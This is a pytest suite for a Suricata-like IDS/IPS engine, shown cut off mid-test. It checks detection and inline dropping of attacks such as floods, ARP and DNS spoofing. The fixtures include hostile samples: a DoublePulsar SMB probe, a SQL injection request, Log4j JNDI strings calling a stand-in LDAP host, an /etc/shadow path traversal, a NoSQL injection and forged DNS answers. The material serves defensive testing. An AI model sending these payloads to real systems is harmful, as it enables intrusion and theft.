"""
Automated Test Suite for Suricata IDS/IPS Core Engine
Verifies rule parsing, protocol parsers, JA3 calculation, thresholding,
file extraction, and IDS vs. IPS operational modes.
"""

import pytest
import os
import json
import time

from core.engine import SuricataEngine
from core.rule_parser import RuleEngine, SuricataRule
from core.protocol_parser import ProtocolParser, JA3Engine, calculate_community_id
from core.file_extractor import FileExtractor
from core.reputation import ReputationEngine

# SMB DoublePulsar Backdoor Ping Probe (Multiplex ID: 0x51 = 81)
DOUBLEPULSAR_PAYLOAD = (
    b"\x00\x00\x00\x4e"
    b"\xff\x53\x4d\x42"
    b"\x32"
    b"\x00\x00\x00\x00"
    b"\x18"
    b"\x07\xc8"
    b"\x00\x00"
    b"\x00\x00\x00\x00\x00\x00\x00\x00"
    b"\x00\x00"
    b"\x00\x08"
    b"\x04\x00"
    b"\x01\x00"
    b"\x51\x00"
    b"\x0f\x0c"
    b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
)

# SQL Injection HTTP Payload
SQLI_UNION_HTTP = (
    b"GET /products.php?category=1%20UNION%20SELECT%20username,password,credit_card%20FROM%20users-- HTTP/1.1\r\n"
    b"Host: 172.31.0.2\r\n"
    b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    b"Accept: text/html,application/xhtml+xml\r\n"
    b"Connection: close\r\n\r\n"
)

# Log4j JNDI RCE Exploit
LOG4J_HTTP = (
    b"GET /api/v1/auth HTTP/1.1\r\n"
    b"Host: 172.31.16.206\r\n"
    b"User-Agent: ${jndi:ldap://198.51.100.45:1389/Exploit}\r\n"
    b"X-Api-Version: ${jndi:ldap://198.51.100.45:1389/Exploit}\r\n"
    b"Connection: close\r\n\r\n"
)

# Malicious TLS ClientHello with Cobalt Strike JA3 Signature (hash: e684f7d40916b16ce0263d8e191bbfdc)
TLS_COBALT_STRIKE_CLIENT_HELLO = (
    b"\x16\x03\x03\x00\x64\x01\x00\x00\x60\x03\x03"
    b"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    b"\x00"
    b"\x00\x0c\xc0\x2f\xc0\x30\xc0\x13\xc0\x14\x00\x9c\x00\x9d"
    b"\x01\x00"
    b"\x00\x2b"
    b"\x00\x00\x00\x15\x00\x13\x00\x00\x10evil-c2-node.net"
    b"\x00\x0a\x00\x08\x00\x06\x00\x1d\x00\x17\x00\x18"
    b"\x00\x0b\x00\x02\x01\x00"
)

@pytest.fixture
def engine():
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    return eng

def test_community_id_calculation():
    """Verify standard community ID calculation."""
    cid = calculate_community_id("192.168.1.10", "10.0.0.1", 54321, 80, 6)
    assert cid.startswith("1:")
    assert len(cid) > 10

def test_rule_parser_syntax():
    """Verify Suricata rule parsing and option extraction."""
    rule_text = 'alert http $EXTERNAL_NET any -> $HTTP_SERVERS 80 (msg:"TEST SQLi"; http.uri; content:"union"; nocase; content:"select"; classtype:web-application-attack; sid:9999001; rev:1;)'
    rule = SuricataRule(rule_text, line_no=1)
    
    assert rule.action == "alert"
    assert rule.proto == "http"
    assert rule.sid == 9999001
    assert rule.priority == 1
    assert len(rule.contents) == 2
    assert rule.contents[0]["modifier"] == "http.uri"
    assert rule.contents[0]["nocase"] is True

def test_protocol_parser_http():
    """Verify HTTP parser extracts methods, URIs, and headers."""
    http_data = ProtocolParser.parse_http(SQLI_UNION_HTTP)
    assert http_data is not None
    assert http_data["method"] == "GET"
    assert "products.php" in http_data["uri"]
    assert "union" in http_data["uri"].lower()
    assert http_data["hostname"] == "172.31.0.2"

def test_protocol_parser_smb_doublepulsar():
    """Verify SMB parser detects DoublePulsar Multiplex ID 0x51."""
    smb_data = ProtocolParser.parse_smb(DOUBLEPULSAR_PAYLOAD)
    assert smb_data is not None
    assert smb_data["version"] == "SMBv1"
    assert smb_data["multiplex_id"] == 0x51
    assert smb_data["doublepulsar_detected"] is True

def test_ja3_fingerprinting():
    """Verify TLS parser extracts ClientHello parameters and computes JA3."""
    tls_data = ProtocolParser.parse_tls_client_hello(TLS_COBALT_STRIKE_CLIENT_HELLO)
    assert tls_data is not None
    assert tls_data["sni"] == "evil-c2-node.net"
    
    ja3_eng = JA3Engine()
    ja3_str, ja3_hash = ja3_eng.compute_ja3(tls_data)
    assert ja3_hash == "e684f7d40916b16ce0263d8e191bbfdc"
    
    c2_label = ja3_eng.check_malicious_ja3(ja3_hash)
    assert c2_label is not None
    assert "Cobalt Strike" in c2_label

def test_file_extraction_and_hashing(tmp_path):
    """Verify file extractor carves payload and computes SHA256."""
    extractor = FileExtractor(output_dir=str(tmp_path))
    test_binary = b"MZ\x90\x00\x03\x00\x00\x00" + b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    
    rec = extractor.inspect_and_extract(test_binary, "malware_test.exe", "194.26.29.112", "172.31.16.206")
    assert rec["filename"] == "malware_test.exe"
    assert "Windows Executable" in rec["magic"]
    assert len(rec["sha256"]) == 64
    assert len(rec["md5"]) == 32
    assert os.path.exists(rec["file_path"])

def test_ids_mode_passive_inspection(engine):
    """In IDS mode, alerts are generated but packets are NEVER dropped."""
    engine.set_mode("ids")
    meta = {
        "src_ip": "103.203.57.10",
        "dst_ip": "172.31.0.2",
        "src_port": 54321,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": SQLI_UNION_HTTP
    }
    
    res = engine.process_raw_packet(meta)
    assert engine.stats["alerts_generated"] >= 1
    assert engine.stats["drops_enforced"] == 0
    assert len(engine.ips_blocker.get_quarantine_list()) == 0

def test_ips_mode_inline_drop(engine):
    """In IPS mode, attacks trigger drops and source IP is quarantined."""
    engine.set_mode("ips")
    attacker_ip = "190.65.88.160"
    meta = {
        "src_ip": attacker_ip,
        "dst_ip": "172.31.16.206",
        "src_port": 51234,
        "dst_port": 445,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": DOUBLEPULSAR_PAYLOAD
    }
    
    initial_drops = engine.stats["drops_enforced"]
    res = engine.process_raw_packet(meta)
    
    assert engine.stats["drops_enforced"] > initial_drops

    quarantine = engine.ips_blocker.get_quarantine_list()
    blocked_ips = [q["ip"] for q in quarantine]
    assert attacker_ip in blocked_ips

def test_icmp_echo_request_detection(engine):
    """Verify standard single ICMP ping passes cleanly without false positive alerts."""
    engine.set_mode("ips")
    meta = {
        "src_ip": "192.168.1.50",
        "dst_ip": "192.168.1.100",
        "src_port": 8,
        "dst_port": 0,
        "proto": "ICMP",
        "icmp_type": 8,
        "icmp_code": 0,
        "payload": b"abcdefghijklmnopqrstuvwabcdefghi"
    }
    res = engine.process_raw_packet(meta)
    assert res["dropped"] is False

def test_icmp_flood_detection(engine):
    """Verify ICMP Flood is detected by threshold rules and anomaly detector."""
    engine.set_mode("ips")
    attacker_ip = "192.168.1.99"
    initial_alerts = engine.stats["alerts_generated"]
    
    for _ in range(30):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": "192.168.20.100",
            "src_port": 8,
            "dst_port": 0,
            "proto": "ICMP",
            "icmp_type": 8,
            "icmp_code": 0,
            "payload": b"ping_flood_payload"
        }
        res = engine.process_raw_packet(meta)
        
    assert engine.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True

def test_tcp_syn_flood_detection(engine):
    """Verify TCP SYN flood (hping3 -S) is detected and dropped in IPS mode."""
    engine.set_mode("ips")
    attacker_ip = "192.168.1.77"
    initial_alerts = engine.stats["alerts_generated"]
    initial_drops = engine.stats["drops_enforced"]
    
    for _ in range(35):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": "192.168.20.100",
            "src_port": 12345,
            "dst_port": 80,
            "proto": "TCP",
            "tcp_flags": "S",
            "tcp_window": 512,
            "payload": b""
        }
        res = engine.process_raw_packet(meta)
        
    assert engine.stats["alerts_generated"] > initial_alerts
    assert engine.stats["drops_enforced"] > initial_drops


def test_arp_spoofing_detection(engine):
    """Verify ARP cache poisoning is detected and dropped."""
    engine.set_mode("ips")
    initial_alerts = engine.stats["alerts_generated"]
    
    # 1. Legitimate mapping
    meta1 = {
        "src_ip": "192.168.20.55",
        "dst_ip": "192.168.20.100",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "00:11:22:33:44:55",
        "dst_mac": "aa:bb:cc:dd:ee:ff"
    }
    engine.process_raw_packet(meta1)
    
    # 2. Poisoned mapping from attacker MAC continuously received
    meta2 = {
        "src_ip": "192.168.20.55",
        "dst_ip": "192.168.20.100",
        "proto": "ARP",
        "arp_op": 2,
        "src_mac": "de:ad:be:ef:00:01",
        "dst_mac": "aa:bb:cc:dd:ee:ff"
    }
    for _ in range(4):
        res = engine.process_raw_packet(meta2)
    assert engine.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True

def test_ip_spoofing_martian_detection(engine):
    """Verify ingress loopback arriving on WAN interface is dropped."""
    engine.set_mode("ips")
    initial_alerts = engine.stats["alerts_generated"]
    meta = {
        "src_ip": "127.0.0.1",
        "dst_ip": "192.168.20.100",
        "src_port": 54321,
        "dst_port": 80,
        "proto": "TCP",
        "direction": "inbound"
    }
    res = engine.process_raw_packet(meta)
    assert engine.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True

def test_owasp_a01_path_traversal(engine):
    """Verify OWASP A01 path traversal /etc/shadow is detected and dropped."""
    engine.set_mode("ips")
    initial_drops = engine.stats["drops_enforced"]
    meta = {
        "src_ip": "192.168.1.55",
        "dst_ip": "192.168.20.100",
        "src_port": 45123,
        "dst_port": 80,
        "proto": "TCP",
        "http": {
            "uri": "/view?file=../../etc/shadow",
            "method": "GET"
        },
        "payload": b"GET /view?file=../../etc/shadow HTTP/1.1\r\nHost: target\r\n\r\n"
    }
    res = engine.process_raw_packet(meta)
    assert res["dropped"] is True
    assert engine.stats["drops_enforced"] > initial_drops


def test_owasp_a05_nosql_injection(engine):
    """Verify OWASP A05 NoSQL injection $where is detected and dropped."""
    engine.set_mode("ips")
    initial_alerts = engine.stats["alerts_generated"]
    meta = {
        "src_ip": "192.168.1.66",
        "dst_ip": "192.168.20.100",
        "src_port": 45124,
        "dst_port": 80,
        "proto": "TCP",
        "http": {
            "uri": "/users?filter=$where:this.password.length>0",
            "method": "GET"
        },
        "payload": b"GET /users?filter=$where:this.password.length>0 HTTP/1.1\r\n\r\n"
    }
    res = engine.process_raw_packet(meta)
    assert engine.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True

def test_dns_spoofing_detection(engine):
    """Verify DNS Spoofing Poisoned Redirect (SID 1000110 / 1000136) is detected and dropped in IPS mode."""
    engine.set_mode("ips")
    initial_alerts = engine.stats["alerts_generated"]
    initial_drops = engine.stats["drops_enforced"]
    
    # Fake DNS Response with poisoned 0.0.0.0 IP
    fake_dns_payload = (
        b"\x12\x34"               # TXID
        b"\x81\x80"               # Flags: Response, No error
        b"\x00\x01\x00\x01"       # 1 Question, 1 Answer
        b"\x00\x00\x00\x00"       # Authority, Additional
        b"\x06google\x03com\x00"   # QNAME: google.com
        b"\x00\x01\x00\x01"       # QTYPE A, QCLASS IN
        b"\xc0\x0c"               # Name Pointer to google.com
        b"\x00\x01\x00\x01"       # TYPE A, CLASS IN
        b"\x00\x00\x00\x3c"       # TTL 60
        b"\x00\x04"               # Data length: 4 bytes
        b"\x00\x00\x00\x00"       # Poisoned IP: 0.0.0.0
    )
    meta = {
        "src_ip": "192.168.20.200",
        "dst_ip": "192.168.20.100",
        "src_port": 53,
        "dst_port": 54321,
        "proto": "UDP",
        "payload": fake_dns_payload
    }
    res = engine.process_raw_packet(meta)
    assert engine.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True
    assert engine.stats["drops_enforced"] > initial_drops

def test_quic_and_dns_not_dropped_as_udp_flood(engine):
    """Verify normal HTTP/3 (QUIC) and DNS traffic are never flagged as UDP flood."""
    engine.set_mode("ips")
    initial_alerts = engine.stats["alerts_generated"]
    initial_drops = engine.stats["drops_enforced"]

    # 40 QUIC UDP packets (port 443)
    for _ in range(40):
        meta_quic = {
            "src_ip": "163.70.145.35",
            "dst_ip": "192.168.1.64",
            "src_port": 443,
            "dst_port": 62569,
            "proto": "UDP",
            "payload": b"QUIC_DATA_PACKET"
        }
        res = engine.process_raw_packet(meta_quic)
        assert res["dropped"] is False

    # 40 DNS UDP packets (port 53)
    for _ in range(40):
        meta_dns = {
            "src_ip": "192.168.1.64",
            "dst_ip": "8.8.8.8",
            "src_port": 51428,
            "dst_port": 53,
            "proto": "UDP",
            "payload": b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06google\x03com\x00\x00\x01\x00\x01"
        }
        res = engine.process_raw_packet(meta_dns)
        assert res["dropped"] is False

    assert engine.stats["alerts_generated"] == initial_alerts
    assert engine.stats["drops_enforced"] == initial_drops

def test_tcp_fin_ack_teardown_not_dropped(engine):
    """Verify standard TCP connection termination (FIN+ACK) is allowed cleanly."""
    engine.set_mode("ips")
    initial_drops = engine.stats["drops_enforced"]
    meta = {
        "src_ip": "103.211.149.121",
        "dst_ip": "192.168.1.64",
        "src_port": 443,
        "dst_port": 59080,
        "proto": "TCP",
        "tcp_flags": "FA",
        "payload": b""
    }
    res = engine.process_raw_packet(meta)
    assert res["dropped"] is False
    assert engine.stats["drops_enforced"] == initial_drops

def test_ips_mode_alert_anomaly_does_not_quarantine():
    """Verify an alert-only anomaly (like HTTP payload on SSH port 22 mismatch) alerts without quarantining host in IPS mode."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    test_ip = "192.168.1.88"

    meta = {
        "src_ip": test_ip,
        "dst_ip": "192.168.20.100",
        "src_port": 45000,
        "dst_port": 22,
        "proto": "TCP",
        "app_proto": "http",
        "tcp_flags": "PA",
        "payload": b"GET / HTTP/1.1\r\nHost: target\r\n\r\n"
    }
    res = eng.process_raw_packet(meta)
    assert eng.stats["alerts_generated"] > 0
    quarantine = eng.ips_blocker.get_quarantine_list()
    blocked_ips = [q["ip"] for q in quarantine]
    assert test_ip not in blocked_ips

def test_same_interface_bridge_disables_self_forwarding():
    """Verify starting bridge on the same inbound and outbound interface disables forwarding to prevent packet storms."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.start_sniffing(inbound_iface="eth0", outbound_iface="eth0", forward_clean=True)
    assert eng.forwarding_enabled is False
    assert eng.bidirectional is False
    eng.stop_sniffing()

def test_dns_query_flood_dos_detected():
    """Verify high-rate DNS query flood is classified as DoS (SID 9000016), dropped, and quarantined."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    attacker_ip = "192.168.20.199"
    initial_alerts = eng.stats["alerts_generated"]

    for _ in range(55):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": "192.168.20.1",
            "src_port": 54321,
            "dst_port": 53,
            "proto": "UDP",
            "payload": b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06target\x03com\x00\x00\x01\x00\x01"
        }
        res = eng.process_raw_packet(meta)

    assert eng.stats["alerts_generated"] > initial_alerts
    assert res["dropped"] is True
    blocked_ips = [q["ip"] for q in eng.ips_blocker.get_quarantine_list()]
    assert attacker_ip in blocked_ips

def test_multi_port_udp_flood_classified_as_dos():
    """Verify rapid packet flood across multiple ports is classified as DoS, not port sweep."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    attacker_ip = "192.168.20.210"

    for port in range(100, 125):
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": "192.168.20.100",
            "src_port": 40000,
            "dst_port": port,
            "proto": "UDP",
            "payload": b"flood_packet_data"
        }
        res = eng.process_raw_packet(meta)

    quarantine = eng.ips_blocker.get_quarantine_list()
    entry = next((q for q in quarantine if q["ip"] == attacker_ip), None)
    assert entry is not None
    assert "DoS" in entry["reason"] or "Flood" in entry["reason"]

def test_private_lan_to_internet_traffic_is_not_analyzed_or_detected():
    """
    Verify outbound traffic from Private LAN hosts heading to the Internet
    is NOT analyzed, NOT detected as attacks, NOT alerted, and NOT quarantined.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # 1. Private LAN machine browsing an external web server
    meta_web = {
        "src_ip": "192.168.1.64",
        "dst_ip": "14.102.231.203",
        "src_port": 38084,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": b"GET /search?q=union+select HTTP/1.1\r\nHost: 14.102.231.203\r\n\r\n"
    }
    res_web = eng.process_raw_packet(meta_web)
    assert res_web["dropped"] is False
    assert eng.stats["alerts_generated"] == initial_alerts


def test_internal_lab_attack_traffic_remains_protected_and_blocked():
    """
    Verify attacks targeting the internal LAN target (192.168.20.101) or internal DMZ
    are STILL actively analyzed, detected, and dropped.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_drops = eng.stats["drops_enforced"]

    # 1. Attacker in lab attacking internal Windows target with DoublePulsar probe
    meta_attack = {
        "src_ip": "192.168.1.64",
        "dst_ip": "192.168.20.101",
        "src_port": 51234,
        "dst_port": 445,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": DOUBLEPULSAR_PAYLOAD
    }
    res_attack = eng.process_raw_packet(meta_attack)
    assert res_attack["dropped"] is True
    assert eng.stats["drops_enforced"] > initial_drops

    # 2. Inbound attack from Internet IP to internal Windows target
    meta_inbound = {
        "src_ip": "182.159.81.3",
        "dst_ip": "192.168.20.101",
        "src_port": 45000,
        "dst_port": 80,
        "proto": "TCP",
        "tcp_flags": "PA",
        "payload": SQLI_UNION_HTTP
    }
    res_inbound = eng.process_raw_packet(meta_inbound)
    assert res_inbound["dropped"] is True

def test_dns_spoofing_ettercap_testsite_to_private_ip_dropped():
    """
    Verify Ettercap DNS spoofing attack (testsite.com -> 192.168.20.50) is detected and dropped inline.
    Prevents forged DNS responses from poisoning the Windows target's DNS cache.
    """
    import socket, struct
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # Spoofed DNS response: testsite.com -> 192.168.20.50 (TTL 3600)
    header = struct.pack("!HHHHHH", 0x7617, 0x8180, 1, 1, 0, 0)
    question = b"\x08testsite\x03com\x00" + struct.pack("!HH", 1, 1)
    rdata = socket.inet_aton("192.168.20.50")
    answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 3600, 4) + rdata
    spoofed_dns = header + question + answer

    meta = {
        "src_ip": "192.168.20.50",  # Attacker machine (Kali Linux)
        "dst_ip": "192.168.20.101", # Target machine (Windows 11)
        "src_port": 53,
        "dst_port": 59274,
        "proto": "UDP",
        "payload": spoofed_dns
    }
    res = eng.process_raw_packet(meta)

    # Must be dropped inline so Windows never receives the spoofed answer
    assert res["dropped"] is True
    assert eng.stats["alerts_generated"] > initial_alerts
    assert eng.stats["drops_enforced"] > initial_drops

def test_quic_ipv6_lan_to_google_not_flagged_as_high_rate_udp_flood():
    """
    Verify legitimate secure LAN traffic (IPv6 web browsing to Google via UDP 443 QUIC)
    is NOT falsely detected as High-Rate Multi-Port UDP Flood Attack.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]
    initial_drops = eng.stats["drops_enforced"]

    # Send 25 QUIC UDP packets on port 443 from user's IPv6 host to Google
    src_v6 = "2400:1a00:3b63:27db:dd02:d79f:38fa:46d4"
    dst_v6 = "2001:4860:4841:488::443"

    for _ in range(25):
        meta = {
            "src_ip": src_v6,
            "dst_ip": dst_v6,
            "src_port": 54321,
            "dst_port": 443,
            "proto": "UDP",
            "direction": "outbound",
            "payload": b"QUIC_ENCRYPTED_FRAME_DATA"
        }
        res = eng.process_raw_packet(meta)
        assert res["dropped"] is False

    assert eng.stats["alerts_generated"] == initial_alerts


def test_dns_lookup_flood_attack_classified_as_layer7_dns_flood():
    """
    Verify high-rate DNS lookup attack is classified as Layer 7 DNS Query Flood (SID 9000016),
    and NOT misclassified as High-Rate Multi-Port UDP Flood Attack (SID 9000009).
    """
    import struct
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    attacker_ip = "192.168.20.222"

    for i in range(25):
        # DNS Query packet targeting port 53
        header = struct.pack("!HHHHHH", 0x1000 + i, 0x0100, 1, 0, 0, 0)
        question = b"\x06target\x03com\x00" + struct.pack("!HH", 1, 1)
        meta = {
            "src_ip": attacker_ip,
            "dst_ip": "192.168.20.1",
            "src_port": 50000 + i,  # Client ephemeral ports vary
            "dst_port": 53,
            "proto": "UDP",
            "payload": header + question
        }
        res = eng.process_raw_packet(meta)

    # Must be quarantined under DNS Query Flood (SID 9000016)
    quarantine = eng.ips_blocker.get_quarantine_list()
    entry = next((q for q in quarantine if q["ip"] == attacker_ip), None)
    assert entry is not None
    assert entry["sid"] == 9000016
    assert "DNS Query Flood" in entry["reason"]
    assert "Multi-Port UDP Flood" not in entry["reason"]

def test_ms_terminal_server_non_standard_port_and_low_syn_rate_not_flagged():
    """
    Verify normal Internet return traffic to client ephemeral ports (SID 2010937)
    and low-volume Microsoft connection establishment (5 SYNs) do NOT generate false alerts.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. Normal Internet return traffic from 14.102.231.201 to Windows client ephemeral port 58388
    # with payload starting with \x03\x00\x00 (TPKT / SSL / binary)
    for _ in range(10):
        meta_rdp_reply = {
            "src_ip": "14.102.231.201",
            "dst_ip": "192.168.20.101",
            "src_port": 443,
            "dst_port": 58388,
            "proto": "TCP",
            "tcp_flags": "PA",
            "payload": b"\x03\x00\x00\x13\x0e\xd0\x00\x00"
        }
        res = eng.process_raw_packet(meta_rdp_reply)
        assert res["dropped"] is False

    # 2. Microsoft server (150.171.22.17) sending 6 standard connection SYNs
    for _ in range(6):
        meta_syn = {
            "src_ip": "150.171.22.17",
            "dst_ip": "192.168.20.101",
            "src_port": 443,
            "dst_port": 63033,
            "proto": "TCP",
            "tcp_flags": "S",
            "payload": b""
        }
        res_syn = eng.process_raw_packet(meta_syn)
        assert res_syn["dropped"] is False

    # Zero alerts should be generated on clean background traffic
    assert eng.stats["alerts_generated"] == initial_alerts


def test_protected_lan_target_192_168_20_101_never_quarantined():
    """Verify protected LAN client 192.168.20.101 is whitelisted and cannot be quarantined."""
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    
    # Try to quarantine 192.168.20.101
    eng.ips_blocker.should_drop("192.168.20.101", rule_action="drop", priority=1, sid=1000004, reason="Test Attack")
    quarantine = eng.ips_blocker.get_quarantine_list()
    blocked_ips = [q["ip"] for q in quarantine]
    assert "192.168.20.101" not in blocked_ips

def test_scapy_dns_packet_without_raw_layer_dropped_inline():
    """Verify live Scapy DNS packet without Raw layer is parsed and dropped inline in IPS mode."""
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    
    # Build Scapy DNS spoof response (no Raw layer)
    pkt = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=58427) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="testsite.com"), an=DNSRR(rrname="testsite.com", rdata="192.168.20.50"))
    )
    assert not pkt.haslayer("Raw")
    is_dropped = eng.process_scapy_packet(pkt, direction="outbound")
    assert is_dropped is True

def test_public_internet_return_traffic_not_flagged_as_syn_flood_or_scan():
    """
    Verify public Internet return traffic (e.g. 52.123.128.14, 14.102.231.201)
    to private client ephemeral ports (58815, 62473) is NOT flagged as attack.
    """
    eng = SuricataEngine(config_path="./config/suricata.yaml")
    eng.set_mode("ips")
    initial_alerts = eng.stats["alerts_generated"]

    # 1. Microsoft server (52.123.128.14:443) replying with SYN-ACK to host (192.168.1.76:58815)
    for _ in range(15):
        meta_ms = {
            "src_ip": "52.123.128.14",
            "dst_ip": "192.168.1.76",
            "src_port": 443,
            "dst_port": 58815,
            "proto": "TCP",
            "tcp_flags": "SA",
            "payload": b""
        }
        res = eng.process_raw_packet(meta_ms)
        assert res["dropped"] is False

    # 2. ISP public gateway (14.102.231.201) return traffic to target (192.168.20.101:62473)
    for _ in range(15):
        meta_isp = {
            "src_ip": "14.102.231.201",
            "dst_ip": "192.168.20.101",
            "src_port": 443,
            "dst_port": 62473,
            "proto": "TCP",
            "tcp_flags": "PA",
            "payload": b"\x03\x00\x00\x13"
        }
        res_isp = eng.process_raw_packet(meta_isp)
        assert res_isp["dropped"] is False

    assert eng.stats["alerts_generated"] == initial_alerts


def test_dns_spoof_detection_in_ids_vs_prevention_in_ips_mode():
    """
    Verify DNS spoofing is:
    - DETECTED ONLY (allowed, not dropped) in IDS mode.
    - PREVENTED (blocked, dropped inline) in IPS mode.
    """
    import struct
    # Build spoofed DNS answer: testsite.com -> 192.168.20.50
    header = struct.pack("!HHHHHH", 0x1234, 0x8180, 1, 1, 0, 0)
    question = b"\x08testsite\x03com\x00" + struct.pack("!HH", 1, 1)
    answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 300, 4) + bytes([192, 168, 20, 50])
    dns_payload = header + question + answer

    # 1. In IDS Mode: Alert generated with action allowed, packet NOT dropped
    eng_ids = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ids.set_mode("ids")
    meta_ids = {
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 58427,
        "proto": "UDP",
        "payload": dns_payload
    }
    res_ids = eng_ids.process_raw_packet(meta_ids)
    assert res_ids["dropped"] is False
    assert eng_ids.stats["alerts_generated"] > 0
    assert len(eng_ids.ips_blocker.get_quarantine_list()) == 0

    # 2. In IPS Mode: Alert generated with action blocked, packet DROPPED inline
    eng_ips = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ips.set_mode("ips")
    meta_ips = {
        "src_ip": "8.8.8.8",
        "dst_ip": "192.168.20.101",
        "src_port": 53,
        "dst_port": 58427,
        "proto": "UDP",
        "payload": dns_payload
    }
    res_ips = eng_ips.process_raw_packet(meta_ips)
    assert res_ips["dropped"] is True
    assert eng_ips.stats["drops_enforced"] > 0

def test_youtube_and_testsite_dns_spoofing_prevented_in_ips_and_allowed_in_ids():
    """
    Verify:
    1. Legitimate DNS answers for youtube.com and testsite.com pass with 0 alerts.
    2. Spoofed/fake IP resolutions for youtube.com and testsite.com are:
       - PREVENTED and DROPPED in IPS mode.
       - BYPASSED and ALLOWED (alert only) in IDS mode.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng_ips = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ips.set_mode("ips")
    eng_ids = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ids.set_mode("ids")

    # 1. Legitimate youtube.com answer (192.178.211.190)
    pkt_yt_ok = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54321) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="192.178.211.190"))
    )
    assert eng_ips.process_scapy_packet(pkt_yt_ok) is False

    # 2. Legitimate testsite.com answer (15.197.225.128)
    pkt_ts_ok = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54322) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="testsite.com"), an=DNSRR(rrname="testsite.com", rdata="15.197.225.128"))
    )
    assert eng_ips.process_scapy_packet(pkt_ts_ok) is False

    # 3. Spoofed youtube.com fake answer (192.168.20.50)
    pkt_yt_fake = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54323) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="youtube.com"), an=DNSRR(rrname="youtube.com", rdata="192.168.20.50"))
    )
    # IN IPS MODE: MUST BE DROPPED (PREVENTED)
    assert eng_ips.process_scapy_packet(pkt_yt_fake) is True
    # IN IDS MODE: MUST BE ALLOWED (BYPASSED)
    assert eng_ids.process_scapy_packet(pkt_yt_fake) is False

    # 4. Spoofed testsite.com fake answer (192.168.20.50)
    pkt_ts_fake = (
        IP(src="8.8.8.8", dst="192.168.20.101") /
        UDP(sport=53, dport=54324) /
        DNS(qr=1, ancount=1, qd=DNSQR(qname="testsite.com"), an=DNSRR(rrname="testsite.com", rdata="192.168.20.50"))
    )
    # IN IPS MODE: MUST BE DROPPED (PREVENTED)
    assert eng_ips.process_scapy_packet(pkt_ts_fake) is True
    # IN IDS MODE: MUST BE ALLOWED (BYPASSED)
    assert eng_ids.process_scapy_packet(pkt_ts_fake) is False


def test_cloudflare_dns_replies_never_flagged_as_flood_and_192_168_1_x_spoofs_dropped():
    """
    Validates scenario from user screenshots:
    1. Upstream DNS resolver (1.1.1.1:53) returning 30 responses to client 192.168.1.76:52744
       is NEVER quarantined or flagged as Layer 7 DNS Query Flood.
    2. Spoofed responses testsite.com -> 192.168.1.4 and youtube.com -> 192.168.1.5
       are dropped inline in IPS mode and passed in IDS mode.
    """
    from scapy.all import IP, UDP, DNS, DNSQR, DNSRR
    eng_ips = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ips.set_mode("ips")
    eng_ids = SuricataEngine(config_path="./config/suricata.yaml")
    eng_ids.set_mode("ids")

    # 1. 30 DNS server responses from 1.1.1.1:53 -> 192.168.1.76
    for i in range(30):
        pkt_reply = (
            IP(src="1.1.1.1", dst="192.168.1.76") /
            UDP(sport=53, dport=52744) /
